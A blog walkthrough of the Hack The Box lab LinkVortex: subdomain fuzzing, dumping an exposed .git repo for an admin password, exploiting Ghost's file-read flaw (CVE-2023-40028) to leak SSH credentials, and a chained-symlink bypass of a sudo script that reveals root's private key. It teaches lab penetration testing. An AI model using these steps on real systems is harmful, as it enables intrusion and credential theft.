---
title: "Hackthebox LinkVortex Walkthrough"
description: "Hackthebox LinkVortex Walkthrough"
date: 2026-12-12 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,LinkVortex,Walkthrough,Linux]
image :
    path : /assets/img/linkvortex/banner.png
---

- LinkVortex is a Linux Medium Level Machine . it runs a Ghost blog with an exposed .git directory on a dev subdomain . i dump the repository , find the admin password in a committed diff , and abuse the Ghost arbitrary file read ( CVE-2023-40028 ) to read a config file holding bob ssh credentials . bob can run a symlink cleanup script as root , and i abuse its content check feature with a chained symlink to read root private ssh key .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/LinkVortex]
└─$ nmap -sC -sV -p- 10.129.231.194 --min-rate=5000 -oN linkovortex.nmap
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd
|_http-title: Did not follow redirect to http://linkvortex.htb/
```

- i added linkvortex.htb to my hosts file and fuzzed for subdomains , finding `dev` .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/LinkVortex]
└─$ ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://linkvortex.htb/ -H 'Host: FUZZ.linkvortex.htb' -fs 230
dev                     [Status: 200, Size: 2538, Words: 670, Lines: 116, Duration: 92ms]
```

![](/assets/img/linkvortex/20260110174135.png)

![](/assets/img/linkvortex/20260110174143.png)

- the main site is a Ghost blog , and the dev subdomain had an exposed .git directory , so i dumped it .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/LinkVortex]
└─$ git-dumper http://dev.linkvortex.htb/.git/ linkvortex
```

![](/assets/img/linkvortex/20260110174645.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- there was a Dockerfile pinning Ghost 5.58.0 and a custom config path . the admin password was hiding in a staged change in the repo .

```
┌──(kali㉿kali)-[~/…/Hackthebox/Labs/LinkVortex/linkvortex]
└─$ git restore --staged . && git diff
-            const password = 'thisissupersafe';
+            const password = 'OctopiFociPilfer45';
```

![](/assets/img/linkvortex/20260110205847.png)

![](/assets/img/linkvortex/20260110210048.png)

![](/assets/img/linkvortex/20260110210259.png)

![](/assets/img/linkvortex/20260110210251.png)

- Ghost 5.58.0 is vulnerable to an authenticated arbitrary file read ( CVE-2023-40028 ) . i logged into the admin with `admin@linkvortex.htb` and that password and ran a public exploit .

![](/assets/img/linkvortex/20260110210414.png)

```
┌──(kali㉿kali)-[~/…/Ghost-5.58-Arbitrary-File-Read-CVE-2023-40028]
└─$ ./CVE-2023-40028 -u admin@linkvortex.htb -p 'OctopiFociPilfer45' -h http://linkvortex.htb/
Enter the file path to read (or type 'exit' to quit): /etc/passwd
```

- the app config path was the one baked into the Dockerfile , and reading it leaked bob smtp credentials .

![](/assets/img/linkvortex/20260110212119.png)

```
/var/lib/ghost/config.production.json
      "auth": {
        "user": "bob@linkvortex.htb",
        "pass": "fibber-talented-worth"
      }
```

- that password worked for ssh as bob .

```
┌──(kali㉿kali)-[~/…/Labs/LinkVortex/linkvortex/apps]
└─$ ssh bob@10.129.231.194
bob@linkvortex:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- bob can run a symlink cleanup script as root , and it keeps the CHECK_CONTENT environment variable .

```
bob@linkvortex:~$ sudo -l
User bob may run the following commands on linkvortex:
    (ALL) NOPASSWD: /usr/bin/bash /opt/ghost/clean_symlink.sh *.png
```

- the script moves a png symlink to quarantine and , if CHECK_CONTENT is true , cats whatever it points to . it blocks targets containing `etc` or `root` , so i chained two symlinks : one from root ssh key to a txt file , and a png pointing to that txt file .

```
bob@linkvortex:~$ cat /opt/ghost/clean_symlink.sh
  if /usr/bin/echo "$LINK_TARGET" | /usr/bin/grep -Eq '(etc|root)';then
    /usr/bin/unlink $LINK
  else
    /usr/bin/mv $LINK $QUAR_DIR/
    if $CHECK_CONTENT;then
      /usr/bin/cat $QUAR_DIR/$LINK_NAME 2>/dev/null
```

- the png points at my txt file so the direct target does not contain the blocked words , but the txt file itself points at the key , so cat follows it and leaks root private key .

```
bob@linkvortex:~$ ln -s /root/.ssh/id_rsa something.txt
bob@linkvortex:~$ ln -s /home/bob/something.txt nothing.png
bob@linkvortex:~$ sudo CHECK_CONTENT=true /usr/bin/bash /opt/ghost/clean_symlink.sh /home/bob/nothing.png
Link found [ /home/bob/nothing.png ] , moving it to quarantine
Content:
-----BEGIN OPENSSH PRIVATE KEY-----
....[snip]....
-----END OPENSSH PRIVATE KEY-----
```

- i saved that key and logged in as root .

```
┌──(kali㉿kali)-[~/…/Labs/LinkVortex/linkvortex/apps]
└─$ ssh root@10.129.231.194 -i id_rsa
root@linkvortex:~# cat root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
